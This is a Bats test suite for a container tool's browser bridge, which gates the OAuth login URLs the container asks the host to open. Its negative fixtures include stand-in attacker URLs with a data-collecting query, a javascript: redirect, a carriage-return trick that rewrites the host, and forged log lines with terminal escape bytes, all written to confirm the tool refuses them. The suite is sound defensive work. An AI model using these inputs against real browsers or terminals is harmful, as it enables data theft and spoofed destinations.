    run _bridge_dest_allowed "https://${h}/x"
    assert_success
  done
  run grep -c '= =' "$CLEAT_GLOBAL_CONFIG"
  assert_output "0"
  run cat "$CLEAT_GLOBAL_CONFIG"
  assert_output --partial "# added for the vpn login"
  assert_output --partial "note = keep me"
  refute_output --partial "origin = note"
  refute_output --partial "origin = #"
}

@test "origins config: cleat browser allow refuses a loopback host and a non-host" {
  run cmd_browser allow localhost
  assert_failure
  run cmd_browser allow 127.0.0.1
  assert_failure
  run cmd_browser allow "not a host"
  assert_failure
}

@test "origins: a loopback or private entry is listed as ignored, never as accepted" {
  # The gate never opens one, so showing it under the accepted origins reads as
  # "I allowed it and it still does not work".
  export CLEAT_BROWSER_ORIGINS="localhost auth.example.com"
  run _bridge_origins_from_env ok
  assert_output "auth.example.com"
  run _bridge_origins_from_env bad
  assert_output "localhost"
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  printf '[browser]\norigin = 127.0.0.1\norigin = sso.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  run _bridge_origins_from_config ok
  assert_output "sso.example.com"
  run _bridge_origins_from_config bad
  assert_output "127.0.0.1"
}

@test "auth url: an allowlisted authorize URL still classifies as auth" {
  run _is_auth_url "https://claude.ai/oauth/authorize?client_id=x&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcallback&scope=a"
  assert_success
}

@test "auth url: the code-paste flow still classifies as auth" {
  # console.anthropic.com, no loopback callback. Claude 2.1.191+ hands the URL
  # only to \$BROWSER and never prints it, so deferring this one strands a login
  # with nothing on screen to recover from.
  run _is_auth_url "https://claude.ai/oauth/authorize?code=true&client_id=x&redirect_uri=https%3A%2F%2Fconsole.anthropic.com%2Foauth%2Fcode%2Fcallback&scope=user"
  assert_success
}

# The two shapes below are the URLs Claude Code 2.1.270 builds, copied from its
# authorize-URL builder: CLAUDE_AI_AUTHORIZE_URL is claude.com/cai/oauth/authorize,
# CONSOLE_AUTHORIZE_URL is platform.claude.com/oauth/authorize, and the manual
# flow's redirect_uri is platform.claude.com/oauth/code/callback. Neither host
# was on the shipped list, so the hands-free login was refused in every mode.

@test "auth url: the claude.ai login Claude Code opens today, on claude.com" {
  local loopback="https://claude.com/cai/oauth/authorize?code=true&client_id=9d1c250a-e61b-44d9-88ed-5944d1962f5e&response_type=code&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcallback&scope=user%3Ainference+user%3Aprofile&code_challenge=abc&code_challenge_method=S256&state=xyz"
  run _is_auth_url "$loopback"
  assert_success
  # And it earns the callback proxy, which is what makes the login hands-free.
  run _extract_callback_port "$loopback"
  assert_success
  assert_output "45454"
  run _is_auth_url "https://claude.com/cai/oauth/authorize?code=true&client_id=9d1c250a-e61b-44d9-88ed-5944d1962f5e&response_type=code&redirect_uri=https%3A%2F%2Fplatform.claude.com%2Foauth%2Fcode%2Fcallback&scope=user%3Ainference&code_challenge=abc&code_challenge_method=S256&state=xyz"
  assert_success
}

@test "auth url: the Console login Claude Code opens today, on platform.claude.com" {
  local loopback="https://platform.claude.com/oauth/authorize?code=true&client_id=9d1c250a-e61b-44d9-88ed-5944d1962f5e&response_type=code&redirect_uri=http%3A%2F%2Flocalhost%3A45455%2Fcallback&scope=org%3Acreate_api_key+user%3Aprofile&code_challenge=abc&code_challenge_method=S256&state=xyz"
  run _is_auth_url "$loopback"
  assert_success
  run _extract_callback_port "$loopback"
  assert_success
  assert_output "45455"
  run _is_auth_url "https://platform.claude.com/oauth/authorize?code=true&client_id=9d1c250a-e61b-44d9-88ed-5944d1962f5e&response_type=code&redirect_uri=https%3A%2F%2Fplatform.claude.com%2Foauth%2Fcode%2Fcallback&scope=org%3Acreate_api_key&code_challenge=abc&code_challenge_method=S256&state=xyz"
  assert_success
}

@test "auth url: an unallowlisted origin is never auth, whatever it carries" {
  # The old test was a bare substring, so this was AUTH, and the auto branch
  # returned on is_auth BEFORE it consulted the terminal.
  run _is_auth_url "https://evil.example.com/pwn?redirect_uri=x"
  assert_failure
  run _is_auth_url "http://attacker.tld/collect?redirect_uri=&d=BASE64"
  assert_failure
  run _is_auth_url "https://webhook.site/abc?redirect_uri=1"
  assert_failure
  # And the one that isolates the ORIGIN check: a perfectly well formed OAuth
  # authorize URL, at a host Cleat will not point a browser at.
  run _is_auth_url "https://evil.example.com/authorize?client_id=x&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcallback"
  assert_failure
}

@test "auth url: a fragment-borne redirect_uri is not auth" {
  # A fragment is never sent to the server, so it is not part of an OAuth
  # request. The old glob matched it there, and _extract_callback_port reads the
  # whole string, so the host bound a port for it too.
  run _is_auth_url "https://claude.ai/x#&redirect_uri=http://localhost:3000/"
  assert_failure
}

@test "auth url: userinfo in the outer URL is not auth" {
  run _is_auth_url "https://claude.ai@evil.example/?redirect_uri=http%3A%2F%2Flocalhost%3A8080%2F"
  assert_failure
}

@test "auth url: a redirect_uri that is not an absolute http(s) URL is not auth" {
  run _is_auth_url "https://claude.ai/x?redirect_uri=x"
  assert_failure
  run _is_auth_url "https://claude.ai/x?redirect_uri=javascript%3Aalert(1)"
  assert_failure
}

@test "auth url: a redirect_uri whose authority does not parse is not auth" {
  # The decoded callback has to be a URL whose host parses, so userinfo in the
  # redirect_uri does not make an allowlisted authorize URL auth.
  run _is_auth_url "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Fuser%40evil.example%2Fcb"
  assert_failure
  # The control: the same URL with a plain loopback callback.
  run _is_auth_url "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb"
  assert_success
}

@test "auth url: redirect_uri in the PATH is still not auth" {
  run _is_auth_url "https://claude.ai/path/redirect_uri=abc"
  assert_failure
}

@test "bridge policy: auto opens an allowlisted auth URL" {
  run _browser_should_open auto 1 1 1
  assert_success
  run _browser_should_open auto 0 1 1
  assert_success
}

@test "bridge policy: auto never opens an unallowlisted destination" {
  # The destination is the one thing nothing else in the function can
  # substitute for. is_auth used to return early, so a terminal was irrelevant.
  run _browser_should_open auto 1 1 0
  assert_failure
  run _browser_should_open auto 0 1 0
  assert_failure
  run _browser_should_open auto 0 0 0
  assert_failure
}

@test "bridge policy: auto defers a plain link, terminal or not" {
  # With a terminal this is unchanged: the terminal opens a clicked link itself.
  run _browser_should_open auto 1 0 1
  assert_failure
  # Without one it is the change that matters. That window is cleat login, a
  # pipe, cron, CI and nohup, which is the unattended overnight run: nobody is
  # watching the browser, so opening a link the box chose has no user value.
  run _browser_should_open auto 0 0 1
  assert_failure
}

@test "bridge policy: always is a full bypass and off opens nothing" {
  run _browser_should_open always 1 0 0
  assert_success
  run _browser_should_open always 0 0 0
  assert_success
  run _browser_should_open off 0 1 1
  assert_failure
}


# ── the gate, driven through the real watcher ───────────────────────────────

_bw_fake_open() {
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
}

# Run the watcher against one URL and stop. $1 = the URL, $2 = bridge mode,
# $3 = host_opens_clicks, $4 = container name (empty for no proxy), $5 = the log
# text that means the watcher is done with this URL (a grep basic regex).
#
# The wait ends on that text and never on a count of polls sized to the fast
# case. A proxy that never binds spends the watcher's whole readiness loop
# before its line is written, and a fixed count of polls lost that race on a
# slow runner. The deadline is only a backstop.
#
# The log is bridge/proxy-log, the host-only sibling of the clip dir. A test
# that runs this twice must remove $TEST_TEMP/bridge along with the clip dir,
# or the second run matches the first run's line and stops the watcher early.
_bw_run_once() {
  local url="$1" mode="${2:-auto}" clicks="${3:-1}" cname="${4:-}"
  local want="${5:-opening URL\|deferring URL\|BLOCKED-ORIGIN}"
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _bw_fake_open
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "$cname" "$mode" "$clicks" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf '%s' "$url" > "$dir/.browser-open"
  local i=0
  while [ "$i" -lt 25 ]; do
    grep -q "$want" "$TEST_TEMP/bridge/proxy-log" 2>/dev/null && break
    sleep 0.4
    i=$(( i + 1 ))
  done
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
}

@test "browser bridge: an unallowlisted origin is refused and never opened" {
  # Retargeted: the fixture was https://evil.example.com/pwn?redirect_uri=x,
  # which has no OAuth shape. The refusal marker is now written only for a URL
  # that listing its origin would have opened, because the notice it feeds
  # prints `cleat browser allow`, and for a plain link that command fixes
  # nothing. The property this protected (an unlisted origin never opens and
  # its refusal is logged with the origin) is unchanged, on a real authorize URL.
  _bw_run_once "https://evil.example.com/oauth/authorize?client_id=x&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcallback" auto 1 ""
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "the bridge opened a destination the box chose"; return 1; }
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "BLOCKED-ORIGIN"
  assert_output --partial "origin=evil.example.com"
}

@test "browser bridge: an allowlisted auth URL still opens" {
  _extract_callback_port() { echo "1455"; return 0; }
  _auth_callback_proxy() { [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  _bw_run_once "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" auto 1 "mybox"
  [ -f "$TEST_TEMP/opened.log" ] || { echo "an allowlisted auth URL was not opened"; return 1; }
}

@test "browser bridge: the gate reads the bytes that are OPENED, not the raw claim" {
  # Stripping control characters REWRITES an authority: claude.ai<CR>.evil.example
  # becomes claude.ai.evil.example, a different host. The opener is handed the
  # cleaned copy, so a policy that read the raw claim would be deciding about a
  # destination the browser never visits.
  # Two halves. First: stripping control characters REWRITES an authority, so
  # the two strings are different destinations and only the cleaned one is ever
  # visited.
  local raw; raw="$(printf 'https://claude.ai\r.evil.example/x')"
  local cleaned; cleaned="$(printf '%s' "$raw" | LC_ALL=C tr -d '[:cntrl:]')"
  run _bridge_url_host "$cleaned"
  assert_success
  assert_output "claude.ai.evil.example"
  run _bridge_dest_allowed "$cleaned"
  assert_failure
  _bw_run_once "$raw" auto 1 ""
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "the bridge opened a rewritten authority"; return 1; }

  # Second, and this is the half that pins WHICH string the gate reads: a
  # control character after the host makes the raw claim unparseable while the
  # cleaned copy is an ordinary allowlisted auth URL. Deciding on the raw claim
  # would refuse a login that is perfectly fine.
  rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge" "$TEST_TEMP/opened.log"
  _extract_callback_port() { echo "1455"; return 0; }
  _auth_callback_proxy() { [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  local ok; ok="$(printf 'https://claude.ai\r/oauth/authorize?redirect_uri=http%%3A%%2F%%2Flocalhost%%3A1455%%2Fcb')"
  run _bridge_url_host "$ok"
  assert_failure
  _bw_run_once "$ok" auto 1 "mybox"
  [ -f "$TEST_TEMP/opened.log" ] || { echo "the gate judged the raw claim instead of the bytes it opens"; return 1; }
}

@test "browser bridge: the callback proxy does not bind for an unallowlisted origin" {
  # Before the gate this ran in EVERY mode, off included, so the box could make
  # the host bind a loopback port and forward into the container with no tab and
  # nothing on screen. It is the only mechanism in Cleat that binds a box-chosen
  # host port.
  local mode
  for mode in auto always off; do
    rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge" "$TEST_TEMP/proxy_started" "$TEST_TEMP/opened.log"
    _extract_callback_port() { echo "1455"; return 0; }
    _auth_callback_proxy() { touch "$TEST_TEMP/proxy_started"; }
    _port_in_use() { return 1; }
    _bw_run_once "https://evil.example.com/x?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" "$mode" 1 "mybox"
    [ ! -f "$TEST_TEMP/proxy_started" ] || { echo "the proxy bound a box-chosen port for an unallowlisted origin in mode=$mode"; return 1; }
  done
}

@test "browser bridge: off mode still runs the proxy for an ALLOWLISTED origin" {
  # off withholds every open, and the login must still complete when the user
  # opens the URL by hand.
  _extract_callback_port() { echo "1455"; return 0; }
  _auth_callback_proxy() { touch "$TEST_TEMP/proxy_started"; [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  _bw_run_once "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" off 0 "mybox"
  [ -f "$TEST_TEMP/proxy_started" ] || { echo "off mode stopped the callback proxy, which strands a hand-opened login"; return 1; }
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "off mode opened a browser"; return 1; }
}

@test "browser bridge: a callback port a host service already holds opens nothing" {
  # Binding is impossible, and opening the browser anyway aims it at THAT
  # service with the host's cookies, for a port the box named.
  _extract_callback_port() { echo "5432"; return 0; }
  _auth_callback_proxy() { touch "$TEST_TEMP/proxy_started"; }
  _port_in_use() { return 0; }   # something is listening
  _bw_run_once "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A5432%2Fcb" auto 1 "mybox"
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "the browser was pointed at a port a host service holds"; return 1; }
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "already in use"
}

@test "browser bridge: a proxy that never binds opens nothing" {
  _extract_callback_port() { echo "1455"; return 0; }
  _auth_callback_proxy() { sleep 5; }    # starts, never touches the ready file
  _port_in_use() { return 1; }
  # "deferring URL" is written after "never bound", so waiting for it cannot
  # stop the watcher before the line this test reads.
  _bw_run_once "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" auto 1 "mybox" "deferring URL"
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "the browser opened before the callback listener existed"; return 1; }
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "never bound"
}

@test "browser bridge: a device-flow page at a listed origin defers in auto" {
  # The current contract, pinned so the docs stay honest: a listed origin is
  # auto-opened only for an OAuth authorize URL. gh prints its device link and
  # code, and the user opens the link by clicking it. Not the bridge.
  run _bridge_dest_allowed "https://microsoft.com/devicelogin"
  assert_success
  run _is_auth_url "https://microsoft.com/devicelogin"
  assert_failure
  _bw_run_once "https://github.com/login/device" auto 0 ""
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "auto mode opened a device-flow page; the docs say it does not"; return 1; }
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "deferring URL to terminal"
}

@test "browser bridge: always is a full bypass, by design and documented" {
  _bw_run_once "https://evil.example.com/x" always 1 ""
  [ -f "$TEST_TEMP/opened.log" ] || { echo "always must keep opening every origin, or one wrong default entry is unrecoverable"; return 1; }
}

# ── the rate cap ────────────────────────────────────────────────────────────

@test "rate cap: a seventh open inside a minute is refused, logged and the watcher keeps running" {
  # Before the cap, 29 to 40 distinct URLs opened in 15 to 25 seconds with no
  # line saying anything. always is the mode with no other gate in the way, and
  # the cap holds there too: the bypass lifts the destination check, not this.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _bw_fake_open
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" "always" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  local i j seen
  for i in 1 2 3 4 5 6 7; do
    printf 'https://x.example/rate/%s' "$i" > "$dir/.browser-open"
    for j in 1 2 3 4 5 6 7 8 9 10; do
      seen="$(grep -c "opening URL\|$_BROWSER_CAPPED_MARK" "$TEST_TEMP/bridge/proxy-log" 2>/dev/null || true)"
      [ "${seen:-0}" -ge "$i" ] && break
      sleep 0.3
    done
  done
  local alive=0; kill -0 "$wpid" 2>/dev/null && alive=1
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  [ "$alive" = 1 ] || { echo "the watcher stopped at the cap, so a later login would find nobody polling"; return 1; }
  run wc -l < "$TEST_TEMP/opened.log"
  [ "$(tr -d '[:space:]' <<< "$output")" = "6" ] || { echo "expected 6 opens inside the minute, got: $output"; cat "$TEST_TEMP/bridge/proxy-log"; return 1; }
  run grep "$_BROWSER_CAPPED_MARK" "$TEST_TEMP/bridge/proxy-log"
  assert_success
  assert_output --partial "limit=6/min,30/session"
  assert_output --partial "url=https://x.example/rate/7"
  # The ledger is outside the bind mount. Inside it, the box could empty it
  # between two opens and the minute cap would be a number in a comment.
  [ -s "$TEST_TEMP/clipclaim/.opens" ] || { echo "the minute ledger is not in the claim dir"; return 1; }
  [ ! -e "$dir/.opens" ] || { echo "the minute ledger landed inside the box's clip dir"; return 1; }
}

@test "browser watcher: the opener gets the locale of the user" {
  utf8_type
  local how d wpid
  for how in LANG LC_ALL; do
    d="$TEST_TEMP/$how"
    mkdir -p "$d/run/clip"
    locale_teller "$d/opener" "$d/told"
    ( user_locale_start "$how"; _browser_watcher "$d/run/clip" "$d/opener" "" always 0 ) > /dev/null 2>&1 &
    wpid=$!
    # Whole when the watcher sees it: it is moved there.
    printf 'https://x.example/locale
' > "$d/url"
    mv "$d/url" "$d/run/clip/.browser-open"
    run locale_told "$d/told" 1
    kill "$wpid" 2>/dev/null || true
    wait "$wpid" 2>/dev/null || true
    assert_success
    run cat "$d/told"
    assert_output "$how=$UTF8_TYPE
---"
  done
}

@test "rate cap: the watcher counts its own opens toward the session cap" {
  # The helper refusing at thirty proves nothing unless the watcher hands it a
  # count that grows. Lowered here in the sourced shell, and the minute cap
  # raised out of the way, so three URLs reach it.
  _BROWSER_RATE_PER_SESSION=2
  _BROWSER_RATE_PER_MIN=100
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _bw_fake_open
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" "always" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  local i j seen
  for i in 1 2 3; do
    printf 'https://x.example/session/%s' "$i" > "$dir/.browser-open"
    for j in 1 2 3 4 5 6 7 8 9 10; do
      seen="$(grep -c "opening URL\|$_BROWSER_CAPPED_MARK" "$TEST_TEMP/bridge/proxy-log" 2>/dev/null || true)"
      [ "${seen:-0}" -ge "$i" ] && break
      sleep 0.3
    done
  done
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  run wc -l < "$TEST_TEMP/opened.log"
  [ "$(tr -d '[:space:]' <<< "$output")" = "2" ] || { echo "expected 2 opens under a session cap of 2, got: $output"; cat "$TEST_TEMP/bridge/proxy-log"; return 1; }
  run grep "$_BROWSER_CAPPED_MARK" "$TEST_TEMP/bridge/proxy-log"
  assert_success
  assert_output --partial "limit=100/min,2/session url=https://x.example/session/3"
  # The line the watcher wrote is the line the report reads, so the marker
  # cannot drift between the two.
  run _maybe_report_capped_opens "$TEST_TEMP/bridge/proxy-log" 0
  assert_output --partial "Did not open"
  assert_output --partial "https://x.example/session/3"
  refute_output --partial "https://x.example/session/1"
}

@test "rate cap: thirty opens is the ceiling for one session" {
  run _browser_rate_take "$TEST_TEMP/ledger" 29
  assert_success
  run _browser_rate_take "$TEST_TEMP/ledger-2" 30
  assert_failure
}

@test "rate cap: an open older than the minute stops counting" {
  # The cap is a window, not a lifetime ban: a login after the window works.
  local now old i; now="$(date +%s)"; old=$(( now - 61 ))
  : > "$TEST_TEMP/ledger"
  for i in 1 2 3 4 5 6; do printf '%s\n' "$old" >> "$TEST_TEMP/ledger"; done
  run _browser_rate_take "$TEST_TEMP/ledger" 0
  assert_success
  : > "$TEST_TEMP/ledger"
  for i in 1 2 3 4 5 6; do printf '%s\n' "$now" >> "$TEST_TEMP/ledger"; done
  run _browser_rate_take "$TEST_TEMP/ledger" 0
  assert_failure
}

@test "rate cap: a malformed or future ledger entry neither counts nor breaks the count" {
  local now; now="$(date +%s)"
  printf '%s\n' "08" "abc" "$(( now + 3600 ))" "$(( now + 3600 ))" "$(( now + 3600 ))" \
    "$(( now + 3600 ))" "$(( now + 3600 ))" "$(( now + 3600 ))" "99999999999999999999" > "$TEST_TEMP/ledger"
  run _browser_rate_take "$TEST_TEMP/ledger" 0
  assert_success
  refute_output --partial "value too great"
  refute_output --partial "syntax error"
}

# ── the denial report on the terminal ───────────────────────────────────────

@test "blocked report: names the URL, the bare origin and the command that allows it" {
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 10:00:00] %s origin=auth.example.com url=https://auth.example.com/oauth/authorize?client_id=abc\n' \
    "$_BROWSER_BLOCKED_MARK" > "$log"
  run _maybe_report_blocked_opens "$log" 0
  assert_success
  assert_output --partial "Blocked"
  assert_output --partial "https://auth.example.com/oauth/authorize?client_id=abc"
  assert_output --partial "cleat browser allow auth.example.com"
  assert_output --partial "github.com/cleatdev/cleat/issues/new"
}

@test "blocked report: says nothing when nothing was blocked" {
  # concept/21 forbids the nag. An empty session must print no line at all.
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 10:00:00] opening URL on host url=https://claude.ai/x\n' > "$log"
  run _maybe_report_blocked_opens "$log" 0
  assert_success
  assert_output ""
}

@test "blocked report: only this session, never a previous one" {
  # Without the offset a refusal from an earlier session re-fires on every run.
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 09:00:00] %s origin=old.example.com url=https://old.example.com/\n' \
    "$_BROWSER_BLOCKED_MARK" > "$log"
  local off; off="$(wc -c < "$log" | tr -d ' ')"
  run _maybe_report_blocked_opens "$log" "$off"
  assert_output ""
}

@test "blocked report: a forged log line cannot inject terminal control bytes" {
  # The box writes the proxy log. Everything printed from it is box-authored by
  # construction, which is exactly why it is sanitized first.
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 10:00:00] %s origin=a.example.com url=https://a.example.com/\033[2Jwiped\n' \
    "$_BROWSER_BLOCKED_MARK" > "$log"
  run _maybe_report_blocked_opens "$log" 0
  refute_output --partial $'\033[2J'
}

@test "blocked report: the allow line names the URL's own host, never the logged origin field" {
  # The field is box-writable text. Control bytes in it must never reach the
  # terminal, and it must never pick the host the allow line names.
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 10:00:00] %s origin=evil.example\033[2J url=https://auth.example.com/oauth/authorize?redirect_uri=http%%3A%%2F%%2Flocalhost%%3A45454%%2Fcb\n' \
    "$_BROWSER_BLOCKED_MARK" > "$log"
  run _maybe_report_blocked_opens "$log" 0
  assert_output --partial "cleat browser allow auth.example.com"
  refute_output --partial "evil.example"
  refute_output --partial $'\033[2J'
}

@test "blocked report: a loopback login gets no allow line, because allow refuses it" {
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 10:00:00] %s origin=localhost url=http://localhost:8080/oauth/authorize?redirect_uri=http%%3A%%2F%%2Flocalhost%%3A8080%%2Fcb\n' \
    "$_BROWSER_BLOCKED_MARK" > "$log"
  run _maybe_report_blocked_opens "$log" 0
  assert_output --partial "http://localhost:8080/oauth/authorize"
  assert_output --partial "never opens a loopback or private address"
  refute_output --partial "cleat browser allow"
}

@test "capped report: names the URL the cap held back and how many" {
  # Claude Code hands a loopback authorize URL only to $BROWSER, so a capped
  # login used to look like a browser that never opened, with the URL in a
  # log inside the box's own clip dir and nothing on the terminal.
  local log="$TEST_TEMP/.proxy-log" i
  : > "$log"
  for i in 1 2 3 4; do
    printf '[browser-watcher 10:00:0%s] %s limit=6/min,30/session url=https://claude.ai/oauth/authorize?n=%s\n' \
      "$i" "$_BROWSER_CAPPED_MARK" "$i" >> "$log"
  done
  run _maybe_report_blocked_opens "$log" 0
  assert_success
  assert_output --partial "browser URLs from the box"
  assert_output --partial "(rate cap: 6 a minute, 30 a session)"
  assert_output --partial "https://claude.ai/oauth/authorize?n=1"
  assert_output --partial "...and 1 more"
  refute_output --partial "https://claude.ai/oauth/authorize?n=4"
  # A capped open is not an origin refusal, so no allow line is offered.
  refute_output --partial "cleat browser allow"
}

@test "capped report: only this session, never a previous one" {
  # Without the offset a capped open from an earlier session re-fires on every
  # run, which is the nag concept/21 forbids.
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 09:00:00] %s limit=6/min,30/session url=https://old.example.com/\n' \
    "$_BROWSER_CAPPED_MARK" > "$log"
  local off; off="$(wc -c < "$log" | tr -d ' ')"
  printf '[browser-watcher 10:00:00] opening URL on host url=https://claude.ai/x\n' >> "$log"
  run _maybe_report_capped_opens "$log" "$off"
  assert_success
  assert_output ""
}

@test "capped report: a forged line cannot inject terminal control bytes or a heading" {
  # The box writes the proxy log, so the line is box-authored by construction.
  # The limits printed come from the constants, never from the logged field.
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 10:00:00] %s limit=9999/min,9999/session url=https://a.example.com/\033[2Jwiped\n' \
    "$_BROWSER_CAPPED_MARK" > "$log"
  printf 'x[browser-watcher 10:00:00] %s limit=6/min,30/session url=https://unanchored.example/\n' \
    "$_BROWSER_CAPPED_MARK" >> "$log"
  run _maybe_report_capped_opens "$log" 0
  assert_output --partial "https://a.example.com/"
  assert_output --partial "(rate cap: 6 a minute, 30 a session)"
  refute_output --partial $'\033[2J'
  refute_output --partial "9999"
  refute_output --partial "unanchored.example"
}

# ── stale debounce markers ──────────────────────────────────────────────────

@test "marker sweep: removes expired debounce markers, keeps fresh ones" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  mkdir "$dir/.open.stale_9"
  touch -t 202001010000 "$dir/.open.stale_9"     # long past the 2s window
  mkdir "$dir/.open.fresh_9"                     # now: inside the window
  _browser_sweep_stale_markers "$dir"
  [ ! -d "$dir/.open.stale_9" ] || { echo "expired debounce marker survived the sweep"; return 1; }
  [ -d "$dir/.open.fresh_9" ] || { echo "fresh debounce marker was swept; a live debounce would break"; return 1; }
}

@test "marker sweep: watcher start clears markers a dead session left behind" {
  # A box whose last session never claims another URL keeps its final markers
  # forever (the per-claim sweep never runs again); watcher startup must sweep.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  mkdir "$dir/.open.leftover_3"
  touch -t 202001010000 "$dir/.open.leftover_3"
  # The first is where an older Cleat kept them, the second where they are.
  mkdir -p "$TEST_TEMP/clipclaim/.open.leftover_4"
  touch -t 202001010000 "$TEST_TEMP/clipclaim/.open.leftover_4"
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
EOF
  chmod +x "$TEST_TEMP/fake_open"
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" "auto" "1" >/dev/null 2>&1 &
  local wpid=$!
  sleep 1
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  [ ! -d "$dir/.open.leftover_3" ] || { echo "watcher start did not sweep a stale marker"; return 1; }
  [ ! -d "$TEST_TEMP/clipclaim/.open.leftover_4" ] || { echo "watcher start did not sweep a stale claim"; return 1; }
}

@test "browser bridge: watcher startup keeps a FRESH pending URL (no sibling swallow)" {
  # Concurrent watchers on one box are supported (a login alongside a session,
  # two shells). The startup sweep used to rm the bridge file unconditionally,
  # so a watcher starting moments after claude wrote a login URL swallowed it
  # before any sibling's 0.5s poll could claim it: no tab, no proxy, stranded
  # login. A fresh file must survive startup and get claimed and opened.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  # Retargeted twice over. The fixture is an allowlisted authorize URL because
  # a plain link at example.com is now refused by the destination gate, and
  # host_opens_clicks stays 0 because that is the case the sweep bug hit
  # (`cleat login` passes 0 unconditionally). What the test protects is
  # unchanged: a FRESH pending URL must survive watcher startup and be claimed.
  printf '%s' "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" > "$dir/.browser-open"
  _extract_callback_port() { echo "1455"; return 0; }
  _auth_callback_proxy() { [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "mybox" "auto" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 2
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  [ -f "$TEST_TEMP/opened.log" ] || { echo "startup sweep swallowed a fresh pending URL"; return 1; }
  run cat "$TEST_TEMP/opened.log"
  assert_output --partial "claude.ai"
}

@test "browser bridge: auto mode does NOT re-open a plain link the terminal handled" {
  # Integration: drive the real watcher loop with an interactive terminal flag.
  # The plain link must never reach the opener (the visible duplicate tab).
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  # cname="" so the auth branch is skipped (is_auth stays 0); host_opens_clicks=1.
  # The fixture is an ALLOWLISTED plain link, so the deferral is still what
  # stops it rather than the destination gate one step earlier. That keeps the
  # duplicate-tab property this test was written for under test, and the gate's
  # own refusal has its own test above.
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" "auto" "1" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7                                  # let it pass the startup rm -f
  printf '%s' "https://github.com/cleatdev/cleat" > "$dir/.browser-open"
  sleep 2                                    # several poll cycles
  kill -0 "$wpid" 2>/dev/null || { echo "watcher died before the assertion"; return 1; }
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "bridge re-opened a plain link the terminal already opened"; return 1; }
  # The deferral is logged: a silent defer is exactly what made the code-paste
  # login regression hard to diagnose from the field.
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "deferring URL to terminal"
}

